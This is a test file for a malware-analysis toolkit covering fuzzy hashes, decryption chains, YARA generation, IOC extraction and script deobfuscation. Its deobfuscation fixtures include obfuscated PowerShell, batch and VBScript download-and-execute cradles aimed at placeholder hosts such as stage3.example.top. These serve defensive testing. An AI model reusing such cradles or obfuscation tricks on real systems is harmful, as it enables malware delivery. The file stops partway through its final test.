// Analysis tools added in 2.2: fuzzy hashes, signatures, generated YARA rules, transformations,
// indicators of compromise, script deobfuscation, structure recovery, cryptographic keys.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, mkdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { gzipSync, deflateSync, deflateRawSync } from 'node:zlib';
import { createHash, generateKeyPairSync, randomBytes } from 'node:crypto';
import { call, data, elf64, home, put, text, ROOT } from './helpers.ts';
import { ssdeep, ssdeepCompare, tlsh, tlshDiff } from '../src/native/fuzzy.ts';
import { parseOps, runOps, salsa20, tea, rc4 } from '../src/native/transforms.ts';
import { extractIocs, toMisp, toStix, toSuricata } from '../src/native/iocs.ts';
import { WALLETS, blake2b, keccak256 } from '../src/native/wallets.ts';
import { deobfuscate } from '../src/native/deobf.ts';
import { expandKey, SBOX } from '../src/native/keys.ts';
import { parseSig, sigFormats, findMasked } from '../src/native/sigs.ts';
import { VERSION } from '../src/core/version.ts';
import { walkDir } from '../src/util/files.ts';

const hex = (s: string) => Buffer.from(s.replace(/\s/g, ''), 'hex');
const ops = (input: Buffer | string, o: string) => runOps(Buffer.isBuffer(input) ? input : Buffer.from(input), parseOps(o)).out;

// ───── synthetic x86-64 binary ─────
// main: lea rdi,[rip+url] ; call helper ; rdtsc ; mov eax, <data address> ; ret
// helper(p): reads p+8 (8 bytes), writes p+0x10 (4), reads p+0x18 (8), writes p+0x20 (1)
const BASE = 0x400000, TEXT = BASE + 0x1000, DATA = BASE + 0x2000;
function program(extra = Buffer.alloc(0)): Buffer {
  const code = Buffer.alloc(0x80, 0xcc);
  const main = Buffer.concat([hex('53'), hex('488d3d'), Buffer.alloc(4), hex('e8'), Buffer.alloc(4), hex('0f31'), hex('b8'), Buffer.alloc(4), hex('5b c3')]);
  main.writeInt32LE(DATA - (TEXT + 1 + 7), 4);           // lea rdi, [rip+url]
  main.writeInt32LE(0x40 - (1 + 7 + 5), 9);              // call helper (text+0x40)
  main.writeUInt32LE(DATA + 0x40, 16);                   // mov eax, address in .data
  main.copy(code, 0);
  hex('488b4708 c7471001000000 48034718 c6472000 c3').copy(code, 0x40);
  extra.copy(code, 0x60);
  const strs = Buffer.from('http://c2.example.top/gate.php\0'.padEnd(0x40, '\0') + 'Global\\OpsisTestMutex\0unique-marker-string-for-yara-test\0another-distinctive-config-value-9F3A\0', 'latin1');
  return elf64(62, code, { base: BASE, syms: { main: 0, helper: 0x40 }, data: strs });
}

test('ssdeep: published vectors (python-ssdeep) and comparison', () => {
  const a = ssdeep(Buffer.from('Also called fuzzy hashes, Ctph can match inputs that have homologies.'));
  const b = ssdeep(Buffer.from('Also called fuzzy hashes, CTPH can match inputs that have homologies.'));
  assert.equal(a, '3:AXGBicFlgVNhBGcL6wCrFQEv:AXGHsNhxLsr2C');
  assert.equal(b, '3:AXGBicFlIHBGcL6wCrFQEv:AXGH6xLsr2C');
  assert.equal(ssdeep(Buffer.from('Also called fuzzy hashes, ')), '3:AXGBicFlF:AXGHR');
  assert.equal(ssdeepCompare(a, b), 22);
  assert.equal(ssdeepCompare(a, a), 100);
  assert.equal(ssdeep(new Uint8Array(0)), '3::');
  // Large content: block size chosen for 32 to 64 characters; two close versions remain comparable.
  let seed = 7; const big = Buffer.from(Array.from({ length: 200_000 }, () => (seed = (Math.imul(seed, 1103515245) + 12345) >>> 0) >>> 24));
  const near = Buffer.from(big); near.fill(0x41, 100_000, 100_400);
  const h1 = ssdeep(big), h2 = ssdeep(near), [bs, p1] = h1.split(':');
  assert.ok(Number(bs) * 64 >= big.length / 2 && p1.length >= 32 && p1.length <= 64, h1);
  assert.ok(ssdeepCompare(h1, h2) >= 70, `${h1} / ${h2}`);
});

test('TLSH: reference distances (Trend Micro test set) and properties', () => {
  // Hashes and distances published in Testing/exp of the trendmicro/tlsh repository.
  const yossi = 'T11FA1B357F78913B236924271569EA6D1FB2C451C33668484552C812D33138B8C73FFCE', alice = 'T145D18407A78523B35A030267671FA2C2F725402973629B25545EB43C3356679477F7FC';
  const academy = 'T1C8E1E8277B98A6255FA70063B70FBAE1F6618229332C9438084FB331178ADEE53B41D5', english = 'T1E951784702042376169012B1BA5A76EAF36092FC3311A595B4856235278F9F973763EF';
  assert.equal(tlshDiff(yossi, alice), 150);
  assert.equal(tlshDiff(yossi, academy), 265);
  assert.equal(tlshDiff(yossi, english), 270);
  assert.equal(tlshDiff(alice, alice), 0);
  assert.equal(tlsh(Buffer.from('too short')), null);
  let seed = 3; const b = Buffer.from(Array.from({ length: 20_000 }, () => (seed = (Math.imul(seed, 1103515245) + 12345) >>> 0) >>> 24));
  const h = tlsh(b)!, c = Buffer.from(b); c.fill(0, 5000, 5100);
  assert.match(h, /^T1[0-9A-F]{70}$/);
  assert.ok(tlshDiff(h, tlsh(c)!) < 50, 'a small change keeps a small distance');
});

test('transform: official vectors (AES, ChaCha20, RC4, TEA, XTEA, Salsa20) and decoding chains', () => {
  assert.equal(ops(hex('69c4e0d86a7b0430d8cdb78070b4c55a'), 'aes 000102030405060708090a0b0c0d0e0f mode=ecb nopad').toString('hex'), '00112233445566778899aabbccddeeff');
  assert.equal(ops(hex('8ea2b7ca516745bfeafc49904b496089'), 'aes 000102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f mode=ecb nopad').toString('hex'), '00112233445566778899aabbccddeeff');
  const pt = "Ladies and Gentlemen of the class of '99: If I could offer you only one tip for the future, sunscreen would be it.";
  assert.equal(ops(pt, 'chacha20 000102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f 000000000000004a00000000 counter=1').toString('hex').slice(0, 32), '6e2e359a2568f98041ba0728dd0d6981');
  assert.equal(rc4(Buffer.from('Key'), Buffer.from('Plaintext')).toString('hex'), 'bbf316e8d940af0ad3');
  assert.equal(ops('Attack at dawn', 'rc4 "Secret"').toString('hex'), '45a01f645fc35b383552544b9bf5');
  assert.equal(tea(Buffer.alloc(16), Buffer.alloc(8), { xtea: false, enc: true, le: false, rounds: 32 }).toString('hex'), '41ea3a0a94baa940');
  assert.equal(tea(Buffer.alloc(16), Buffer.alloc(8), { xtea: true, enc: true, le: false, rounds: 32 }).toString('hex'), 'dee9d4d8f7131ed9');
  assert.equal(tea(hex('000102030405060708090a0b0c0d0e0f'), hex('4142434445464748'), { xtea: true, enc: true, le: false, rounds: 32 }).toString('hex'), '497df3d072612cb5');
  const k128 = Buffer.alloc(16); k128[0] = 0x80; const k256 = Buffer.alloc(32); k256[0] = 0x80;
  assert.equal(salsa20(k128, Buffer.alloc(8), Buffer.alloc(16)).toString('hex'), '4dfa5e481da23ea09a31022050859936');
  assert.equal(salsa20(k256, Buffer.alloc(8), Buffer.alloc(16)).toString('hex'), 'e3be8fdd8beca2e3ea8ef9475b29a6e7');
  assert.equal(ops(hex('3fa40e8a984d4815'), 'des 0123456789abcdef mode=ecb nopad').toString('hex'), '4e6f772069732074');
  assert.equal(ops('StV1DL6CwTryKyV', 'base58').toString(), 'hello world');
  assert.equal(ops('NBSWY3DP', 'base32').toString(), 'hello');
  assert.equal(ops('<~BOu!rDZ~>', 'base85').toString(), 'hello');
  assert.equal(ops(Buffer.from(deflateSync(Buffer.from('secret payload')).map((x) => x ^ 0x5a)).toString('base64'), 'base64 | xor 0x5a | zlib').toString(), 'secret payload');
  assert.equal(ops(gzipSync(Buffer.from(Buffer.from('final layer').toString('hex'))).toString('base64'), 'auto').toString(), 'final layer');
  assert.equal(ops('\\x48\\u0065l&#108;o %u0021\\n', 'unescape').toString(), 'Hello !\n');
  assert.equal(ops('String.fromCharCode(72,101,108,108,111)', 'charcodes').toString(), 'Hello');
  assert.equal(ops('byyrU', 'rot13 | reverse').toString(), 'Hello');
  assert.equal(ops('abc', 'md5').toString('hex'), '900150983cd24fb0d6963f7d28e17f72');
  assert.equal(ops('123456789', 'crc32').toString('hex'), 'cbf43926');
  assert.equal(ops(ops('message to encrypt', 'des3 0123456789abcdeffedcba9876543210 iv=0011223344556677 enc'), 'des3 0123456789abcdeffedcba9876543210 iv=0011223344556677').toString(), 'message to encrypt');
  assert.equal(ops(ops('GCM data', 'aes 00112233445566778899aabbccddeeff iv=000102030405060708090a0b mode=gcm enc'), 'aes 00112233445566778899aabbccddeeff iv=000102030405060708090a0b mode=gcm').toString(), 'GCM data');
  assert.equal(ops(Buffer.from([0, 0x41, 0x5a, 0x10]), 'xor 0x5a nullsafe').toString('hex'), '001b5a4a');
  assert.throws(() => ops('abc', 'unknown'), /unknown operation/);
  assert.throws(() => ops('zz', 'hex'), /non-hexadecimal/);
});

test('transform (tool): range of a target, opening the result as a new target, list of operations', async () => {
  const elf = program(), f = put('packed.b64', gzipSync(elf).toString('base64'));
  const d = await data('transform', { target: f, ops: 'auto' });
  assert.match(d.type, /^elf/);
  const o = await data('transform', { target: f, ops: 'base64 | gzip', open: true });
  assert.equal(o.new_target.type.split(' ')[0], 'elf');
  const l = await data('transform', { ops: 'list' });
  assert.ok(l.length > 50 && l.some((r: any) => r.operation === 'salsa20'));
  const t = await data('transform', { data: 'SGVsbG8gT3BzaXM=', ops: 'base64' });
  assert.equal(t.content, 'Hello Opsis');
});

test('hashes: hashes, identifiers, comparison and grouping of a folder', async () => {
  const f = put('h/prog', program()), d = await data('hashes', { target: f });
  assert.match(d.sha256, /^[0-9a-f]{64}$/);
  assert.match(d.ssdeep, /^\d+:/);
  assert.match(d.tlsh, /^T1/);
  assert.equal((await data('hashes', { target: f, with: f })).comparison.verdict, 'identical contents');
  let seed = 11; const r = () => Buffer.from(Array.from({ length: 12_000 }, () => (seed = (Math.imul(seed, 1103515245) + 12345) >>> 0) >>> 24));
  const a = r(), b = Buffer.from(a), c = r(); b.fill(0x20, 6000, 6200);
  const dir = join(home, 'f', 'similar'); mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, 'a.bin'), a); writeFileSync(join(dir, 'b.bin'), b); writeFileSync(join(dir, 'c.bin'), c);
  const g = await data('hashes', { path: dir });
  assert.equal(g.files, 3);
  assert.deepEqual(g.similar_groups, [['a.bin', 'b.bin']]);
});

test('folders: a single walk, cap and depth counted, and stated by every folder mode', async () => {
  const root = join(home, 'f', 'tree');
  let d = root; for (let i = 0; i < 18; i++) { d = join(d, `n${i}`); mkdirSync(d, { recursive: true }); }
  writeFileSync(join(d, 'very-deep.txt'), 'x'); // 18 levels: beyond the 16 walked
  for (const n of ['a.txt', 'b.txt', 'c.yar']) writeFileSync(join(root, n), 'contact http://ioc.example.top/x');
  const all = walkDir(root, 100);
  assert.deepEqual([all.files.length, all.capped, all.deep], [3, false, 1]);
  const two = walkDir(root, 2);
  assert.deepEqual([two.files.length, two.capped], [2, true]);
  assert.deepEqual(walkDir(root, 100, (f) => f.endsWith('.yar')).files.map((f) => f.split(/[\\/]/).pop()), ['c.yar']);
  for (const [tool, args] of [['hashes', {}], ['yara', { rules: 'rule a { condition: true }' }], ['secrets', {}], ['iocs', {}]] as [string, object][]) {
    const capped = await call(tool, { path: root, max: 2, ...args }), deep = await call(tool, { path: root, max: 100, ...args });
    assert.ok(capped.limits.includes('list stopped at 2 files (max parameter): there are more'), `${tool}: ${capped.limits}`);
    assert.ok(deep.limits.includes('1 folder beyond 16 levels not walked'), `${tool}: ${deep.limits}`);
  }
  const b = await call('batch', { path: root, tool: 'identify', filter: '\\.txt$', max: 1, chars: 10 });
  assert.equal(b.data.length, 1);
  assert.match(b.limits.join(' | '), /1 file processed out of 1 kept by the filter.*list stopped at 1 file \(max parameter\).*1 result cut at 10 characters/);
});

test('signature: shortest unique signature, search, other version', async () => {
  const f = put('sig/v1', program()), s = await data('signature', { target: f, at: 'helper' });
  assert.equal(s.unique, true);
  assert.equal(s.ida.split(' ')[0], '48');
  const found = await data('signature', { target: f, find: s.x64dbg });
  assert.equal(found.results.length, 1);
  assert.match(found.results[0].function, /helper/);
  // Version 2: same function elsewhere, different padding bytes before it.
  const v2 = put('sig/v2', program(hex('90909090')));
  const s2 = await data('signature', { target: f, at: 'main', in: v2 });
  assert.ok(s2.found_in.results.length >= 1, JSON.stringify(s2));
  // Wildcards: the call and the RIP-relative address are masked.
  assert.match(s2.ida, /48 8D 3D \? \? \? \? E8/);
  const p = parseSig('{ 48 8B [2] C7 }');
  assert.equal(p.bytes.length, 5);
  assert.deepEqual(sigFormats(p).c_mask, 'xx??x');
  assert.equal(findMasked(hex('00 48 8b 47 08 c7 00'), p.bytes, p.mask, 5)[0], 1);
});

test('yara_gen: rule compiled by YARA-X, recognizes the target, leaves out what appears in the clean files', async () => {
  const f = put('yara/sample', program());
  const r = await call('yara_gen', { target: f, code: 2 });
  assert.match(r.data.text, /rule Opsis_sample/);
  assert.match(r.data.text, /unique-marker-string-for-yara-test/);
  assert.match(r.data.verification.target, /recognized/);
  const hit = await data('yara', { target: f, rules: r.data.text });
  assert.ok(Array.isArray(hit) ? hit.length : hit.results?.length ?? JSON.stringify(hit).includes('Opsis_sample'));
  const good = join(home, 'f', 'clean'); mkdirSync(good, { recursive: true });
  writeFileSync(join(good, 'ok.txt'), 'clean text containing unique-marker-string-for-yara-test by chance');
  const r2 = await data('yara_gen', { target: f, exclude: good });
  assert.ok(!r2.text.includes('unique-marker-string-for-yara-test'), 'string present in a clean file: left out');
  assert.match(r2.verification.clean_files, /1 analyzed, 0 false positive/);
});

test('search_code: search in the instructions', async () => {
  const f = put('ins/prog', program()), r = await data('search_code', { target: f, query: '^rdtsc', where: 'instructions' });
  assert.equal(r.length, 1);
  assert.match(r[0].function, /main/);
});

test('infer_struct: fields, sizes, writes; application to the pseudo-C', async () => {
  const f = put('struct/prog', program()), d = await data('infer_struct', { target: f, func: 'helper' });
  const by = Object.fromEntries(d.fields.map((q: any) => [q.offset, q]));
  assert.equal(by['0x8'].size, 8);
  assert.equal(by['0x10'].size, 4);
  assert.equal(by['0x10'].writes, 1);
  assert.equal(by['0x18'].size, 8);
  assert.equal(by['0x20'].size, 1);
  const a = await data('infer_struct', { target: f, func: 'helper', apply: true });
  assert.match(a.applied.prototype, /struct s_helper_\w+ \*/);
  const c = await text('decompile', { target: f, func: 'helper' });
  assert.match(c, /->field_0x10/);
});

test('iocs: network, host, validated wallets; false positives left out; STIX and Suricata', async () => {
  const lines = [
    'GET http://evil-c2.example.xyz/gate.php?id=42 HTTP/1.1', 'connect to 45.77.12.9:8443 then 10.0.0.5', 'version 6.1.7600.16385 and AssemblyVersion 1.0.0.0',
    'see setup.py readme.md and com.google.gson.Gson org.apache.commons.io System.Net.Http o.Run', 'mail: ops@badmail.top',
    'HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater', 'Global\\MtxEvil_2024', '\\\\.\\pipe\\evilpipe',
    'pay 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa not 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb', 'bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq',
    'http://crl.microsoft.com/pki/crl/products/MicCodSigPCA.crl', 'C:\\Users\\dev\\source\\repos\\stealer\\Release\\stealer.pdb', 'CVE-2021-44228', 'https://discord.com/api/webhooks/1/abc', '%APPDATA%\\Microsoft\\updater.exe and more',
  ];
  const r = extractIocs(lines.map((t, i) => ({ text: t, where: `l${i}` })));
  const v = (type: string) => r.iocs.filter((q) => q.type === type).map((q) => q.value);
  assert.deepEqual(v('url').sort(), ['http://evil-c2.example.xyz/gate.php?id=42', 'https://discord.com/api/webhooks/1/abc']);
  assert.deepEqual(v('ipv4'), ['45.77.12.9:8443']);
  assert.deepEqual(v('domain').sort(), ['discord.com', 'evil-c2.example.xyz']);
  assert.deepEqual(v('bitcoin').sort(), ['1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa', 'bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq']);
  assert.deepEqual(v('registry'), ['HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater']);
  assert.deepEqual(v('named_object'), ['Global\\MtxEvil_2024']);
  assert.deepEqual(v('named_pipe'), ['\\\\.\\pipe\\evilpipe']);
  assert.ok(v('path').includes('%APPDATA%\\Microsoft\\updater.exe'));
  assert.equal(r.iocs.find((q) => q.type === 'path' && q.value.endsWith('.pdb'))?.note, 'PDB path (build machine)');
  assert.deepEqual(r.hidden, { benign: 1, reserved: 1 });
  const stix = JSON.parse(toStix(r.iocs, { name: 'x', sha256: '0'.repeat(64) }));
  assert.equal(stix.type, 'bundle');
  assert.ok(stix.objects.some((o: any) => o.pattern === "[url:value = 'http://evil-c2.example.xyz/gate.php?id=42']"));
  assert.ok(stix.objects.some((o: any) => o.pattern === "[windows-registry-key:key = 'HKEY_CURRENT_USER\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\Updater']"));
  const sur = toSuricata(r.iocs);
  assert.match(sur, /dns\.query; content:"evil-c2\.example\.xyz"/);
  assert.ok(!/dns\.query; content:"discord\.com"/.test(sur), 'no DNS rule on a legitimate service');
  const f = put('iocs/sample.txt', lines.join('\n')), t = await data('iocs', { target: f, defang: true });
  assert.ok(t.url.some((q: any) => q.value === 'hxxp://evil-c2[.]example[.]xyz/gate.php?id=42'));
});

test('wallets: 19 currencies recognized by their checksum, one altered character refused, exports that say what they leave out', async () => {
  // The two hash functions Node lacks: published values, and BLAKE2b of 64 bytes as Node computes it
  assert.equal(keccak256(Buffer.alloc(0)).toString('hex'), 'c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470'); assert.equal(keccak256(Buffer.from('transfer(address,uint256)')).toString('hex', 0, 4), 'a9059cbb');
  for (const n of [0, 1, 127, 128, 129, 300]) { const d = Buffer.from(Array.from({ length: n }, (_, i) => (i * 7 + n) & 255)); assert.equal(blake2b(d, 64).toString('hex'), createHash('blake2b512').update(d).digest('hex')); }
  // Dash has no address as public as those below: one is built, version 0x4c and twenty bytes
  const body = Buffer.concat([Buffer.from([0x4c]), Buffer.from(Array.from({ length: 20 }, (_, i) => i * 11))]), sum = createHash('sha256').update(createHash('sha256').update(body).digest()).digest().subarray(0, 4); let v = BigInt(`0x${Buffer.concat([body, sum]).toString('hex')}`), dash = '';
  for (; v; v /= 58n) dash = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz'[Number(v % 58n)] + dash;
  const known: [string, ...string[]][] = [
    ['bitcoin', '3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy', 'bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4', 'bc1p0xlxvlhemja6c4dqv22uapctqupfhlxm9h8z3k2e72q4k9hcz7vqzk5jj0'], ['litecoin', 'LM2WMpR1Rp6j3Sa59cMXMs1SPzj9eXpGc1', 'ltc1qw508d6qejxtdg4y5r3zarvary0c5xw7kgmn4n9'],
    ['monero', '44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYBb98uNbr2VBBEt7f2wfn3RVGQBEP3A', '888tNkZrPN6JsEgekjMnABU4TBzc2Dt29EPAvkRxbANsAnjyPbb3iQ1YBRk1UXcdRsiKc9dhwMVgN5S9cQUiyoogDavup3H'],
    ['nano', 'nano_1111111111111111111111111111111111111111111111111111hifc8npp', 'xrb_1111111111111111111111111111111111111111111111111111hifc8npp'], ['dogecoin', 'DH5yaieqoZN36fDVciNyRueRGvGLR3mr7L'], ['dash', dash], ['zcash', 't1VmmGiyjVNeCjxDZzg7vZmd99WyzVby9yC'],
    ['bitcoin_cash', 'bitcoincash:qpm2qsznhks23z7629mms6s4cwef74vcwvy22gdx6a', 'qpm2qsznhks23z7629mms6s4cwef74vcwvy22gdx6a'], ['tron', 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t'], ['ripple', 'rHb9CJAWyB4rj91VRWn96DkukG4bwdtyTh', 'rrrrrrrrrrrrrrrrrrrrrhoLvTp'],
    ['stellar', 'GAAZI4TCR3TY5OJHCTJC2A4QSY6CJWJH5IAJTGKIN2ER7LBNVKOCCWN7'], ['cardano', 'addr1qx2fxv2umyhttkxyxp8x0dlpdt3k6cwng5pxj3jhsydzer3n0d3vllmyqwsx5wktcd8cc3sq835lu7drv2xwl2wywfgse35a3x', 'Ae2tdPwUPEZFRbyhz3cpfC2CumGzNkFBN2L42rcUc2yjQpEkxDbkPodpMAi'],
    ['polkadot', '15oF4uVJwmo4TdGW7VfQxNLavjCXviqxT9S1MgbjMNHr6Sp5', 'HNZata7iMYWmk5RvZRTiAsSDhV8366zq2YGb3tLH5Upf74F', '5GrwvaEF5zXb26Fz9rcQpDWS57CtERHpNehXCPcNoHGKutQY'], ['algorand', 'VCMJKWOY5P5P7SKMZFFOCEROPJCZOTIJMNIYNUCKH7LRO45JMJP6UYBIJA'],
    ['tezos', 'tz1VSUr8wwNhLAzempoch5d6hLRiTh8Cjcjb', 'KT1PWx2mnDueood7fEmfbBDKx1D9BAnnXitn'], ['ton', 'EQDtFpEwcFAEcRe5mLVh2N6C0x-_hJEM7W61_JLnSF74p4q2'], ['cosmos', 'cosmos1hsk6jryyqjfhp5dhc55tc9jtckygx0eph6dd02'],
  ];
  const find = (s: string) => extractIocs([{ text: s, where: 'x' }]).iocs.filter((q) => (WALLETS as readonly string[]).includes(q.type));
  for (const [type, ...list] of known) for (const a of list) {
    assert.deepEqual(find(`pay ${a} today`).map((q) => [q.type, q.value]), [[type, a]], a);
    // Another character of the same alphabet in the middle
    const i = a.length >> 1, other = [...a.slice(-20)].find((c) => c !== a[i])!; assert.deepEqual(find(`pay ${a.slice(0, i)}${other}${a.slice(i + 1)} today`), [], `altered ${a}`);
  }
  // Ethereum: the capitals are the checksum, and may be missing; Solana has none, the words around it decide
  assert.deepEqual(['0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed', '0x5aaeb6053f3e94c9b9a09f33669435e7ef1beaed', '0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAEd'].map((a) => find(a).map((q) => [q.type, q.note])[0]), [['ethereum', undefined], ['ethereum', undefined], ['ethereum', 'its capitals do not match its checksum (EIP-55)']]);
  const sol = 'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v'; assert.deepEqual(find(`id ${sol}`), []); assert.equal(find(`Solana mint ${sol}`)[0].type, 'solana');
  const f = put('iocs/wallets.txt', `${known[3][1]}\n${known[0][1]}\nhttp://drain.example.xyz/a\n`), t = await data('iocs', { target: f, type: 'wallet' }); assert.deepEqual(Object.keys(t).filter((k) => (WALLETS as readonly string[]).includes(k)).sort(), ['bitcoin', 'nano']);
  assert.match(await text('iocs', { target: f, format: 'stix' }), /2 values without an equivalent in this format, left out: 1 bitcoin, 1 nano/);
  const misp = JSON.parse(toMisp(extractIocs([{ text: known[3][1], where: 'x' }]).iocs, { name: 'x' })), at = (misp.Event ?? misp.response?.[0]?.Event ?? misp).Attribute.find((q: any) => q.value === known[3][1]); assert.equal(at.type, 'text'); assert.match(at.comment, /Wallet address \(nano\)/);
});

test('deobfuscate: three-layer PowerShell, VBScript, batch', async () => {
  const inner = "$u = 'http://stage3.example.top/payload.ps1'\n(New-Object Net.WebClient).DownloadString($u) | Out-File \"$env:TEMP\\x.ps1\"";
  const layer2 = `IEX (New-Object IO.StreamReader(New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('${deflateRawSync(Buffer.from(inner)).toString('base64')}'),[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()`;
  const ps = ["$a = 'pow' + 'ers' + 'hell'", "$b = ('{2}{0}{1}' -f 'xec','ution','-E')", "& $a $b -nop -enc " + Buffer.from(layer2, 'utf16le').toString('base64'), "$k = ((72,101,108,108,111)|%{[char]$_})-join''", "$r = 'eulav-terces'[-1..-12] -join ''", ".($env:ComSpec[4,15,25]-join'') 'Write-Host done'", "Write-Host 'he said \"yes\" and $a stays here'"].join('\n');
  const r = deobfuscate(ps);
  assert.equal(r.lang, 'powershell');
  assert.match(r.text, /& 'powershell' '-Execution'/);
  assert.match(r.text, /\$k = 'Hello'/);
  assert.match(r.text, /\$r = 'secret-value'/);
  assert.match(r.text, /Invoke-Expression 'Write-Host done'/);
  assert.match(r.text, /Write-Host 'he said "yes" and \$a stays here'/);
  assert.ok(r.layers.some((q) => q.text.includes("DownloadString('http://stage3.example.top/payload.ps1')")), JSON.stringify(r.layers.map((q) => q.text)));
  assert.ok(r.behaviors.includes('download'));
  const vb = deobfuscate('Dim s, u\r\nu = "ht" & "tp://" & Chr(118) & Chr(98) & Chr(115) & ".example.top/d.exe"\r\ns = StrReverse("llehS.tpircSW")\r\nSet o = CreateObject(s)\r\no.Run Replace("cmXXd /c start " & u, "XX", ""), 0', 'vbscript');
  assert.match(vb.text, /^Dim s, u/);
  assert.match(vb.text, /CreateObject\("WScript\.Shell"\)/);
  assert.match(vb.text, /o\.Run "cmd \/c start http:\/\/vbs\.example\.top\/d\.exe", 0/);
  const bat = deobfuscate('@echo off\r\nset x=pow^e^rsh^ell\r\nset z=abcdefghijklmnopqrstuvwxyz\r\n%x% -nop -c "iwr http://bat.example.top/%z:~2,1%%z:~0,1%%z:~19,1%.ps1 | iex"\r\n%comspec:~-7,3% /c echo %PUBLIC:~-6%', 'batch');
  assert.match(bat.text, /powershell -nop -c "iwr http:\/\/bat\.example\.top\/cat\.ps1 \| iex"/);
  assert.match(bat.text, /cmd \/c echo Public/);
  assert.equal(bat.layers[0]?.lang, 'powershell');
  const f = put('scripts/l.ps1', ps), d = await data('deobfuscate', { target: f });
  assert.ok(d.indicators.some((q: any) => q.value === 'http://stage3.example.top/payload.ps1'));
  // iocs also sees what the layers hide (UTF-16 Base64 then a Deflate stream), without concatenation fragments
  const io = await data('iocs', { target: f });
  assert.ok(io.url?.some((q: any) => q.value === 'http://stage3.example.top/payload.ps1'), JSON.stringify(io));
  const batUrls = (await data('iocs', { target: put('scripts/r.bat', '@echo off\r\nset z=abcdefghijklmnopqrstuvwxyz\r\npowershell -c "iwr http://bat.example.top/%z:~2,1%%z:~0,1%%z:~19,1%.ps1"') })).url.map((q: any) => q.value);
  assert.deepEqual(batUrls, ['http://bat.example.top/cat.ps1']);
});

test('find_keys: AES tables (FIPS and reversed words), RSA/EC/Ed25519, PEM, certificate, WIF', async () => {
  assert.deepEqual([SBOX[0], SBOX[1], SBOX[0x53]], [0x63, 0x7c, 0xed]);
  const w = (e: Uint8Array, i: number) => Buffer.from(e.subarray(4 * i, 4 * i + 4)).toString('hex');
  assert.equal(w(expandKey(hex('2b7e151628aed2a6abf7158809cf4f3c')), 43), 'b6630ca6');
  assert.equal(w(expandKey(hex('8e73b0f7da0e6452c810f32b809079e562f8ead2522c6b7b')), 51), '01002202');
  assert.equal(w(expandKey(hex('603deb1015ca71be2b73aef0857d77811f352c073b6108d72d9810a30914dff4')), 59), '706c631e');
  const cert = Buffer.from('MIIBmjCCAT+gAwIBAgIUMnkeaINE1i2gNgrE8bJDJatg7VQwCgYIKoZIzj0EAwIwITEfMB0GA1UEAwwWT3BzaXMgVGVzdCBDZXJ0aWZpY2F0ZTAgFw0yNjEyMTUxMDU0MTJaGA8yMTI2MTEyMTEwNTQxMlowITEfMB0GA1UEAwwWT3BzaXMgVGVzdCBDZXJ0aWZpY2F0ZTBZMBMGByqGSM49AgEGCCqGSM49AwEHA0IABKm5j6wLgb78murJ4ehCGNLqMatJbt/x73jkoCceNzuqOb+N5F2hd8VbwcAfEKn9Qp2LZ01Loaw0ddPMwsZzgmujUzBRMB0GA1UdDgQWBBR7ZcMyOIygEmoy3DkCNsFMou2sCzAfBgNVHSMEGDAWgBR7ZcMyOIygEmoy3DkCNsFMou2sCzAPBgNVHRMBAf8EBTADAQH/MAoGCCqGSM49BAMCA0kAMEYCIQDb4a9thYXM4KChldcwIiVbXuxmN2THDfT+f4f7f8WDZgIhALT2DQnZFo/ifpAKtDz/XjRc9qAZjaKmYkhjHq6dwC0D', 'base64');
  const sw = (e: Uint8Array) => { const o = Buffer.from(e); for (let i = 0; i < o.length; i += 4) o.subarray(i, i + 4).reverse(); return o; };
  const rsa = generateKeyPairSync('rsa', { modulusLength: 2048 }), ec = generateKeyPairSync('ec', { namedCurve: 'P-256' }), ed = generateKeyPairSync('ed25519');
  const dump = randomBytes(1 << 19), at = (o: number, b: Uint8Array) => Buffer.from(b).copy(dump, o);
  at(0x1000, expandKey(hex('2b7e151628aed2a6abf7158809cf4f3c')));
  at(0x3000, sw(expandKey(hex('603deb1015ca71be2b73aef0857d77811f352c073b6108d72d9810a30914dff4'))));
  at(0x10000, rsa.privateKey.export({ type: 'pkcs1', format: 'der' })); at(0x20000, rsa.privateKey.export({ type: 'pkcs8', format: 'der' }));
  at(0x30000, ec.privateKey.export({ type: 'sec1', format: 'der' })); at(0x40000, ed.privateKey.export({ type: 'pkcs8', format: 'der' }));
  at(0x50000, Buffer.from(ec.privateKey.export({ type: 'pkcs8', format: 'pem' }) as string)); at(0x60000, cert);
  at(0x70000, Buffer.from(' 5HueCGU8rMjxEXxiPuD5BDku4MkFqeZyd4dZ1jvhTVqvbTLvyTJ 5HueCGU8rMjxEXxiPuD5BDku4MkFqeZyd4dZ1jvhTVqvbTLvyTK '));
  // Arbitrary bytes just before a key that mimic a longer DER header (30 82 …, 30 xx): the key is still found.
  dump[0x30000 - 2] = 0x30; dump[0x30000 - 1] = 0x82; dump[0x40000 - 1] = 0x30;
  const f = put('keys/memory.dmp', dump), d = await data('find_keys', { target: f, reveal: true });
  const types = d.keys.map((q: any) => q.type);
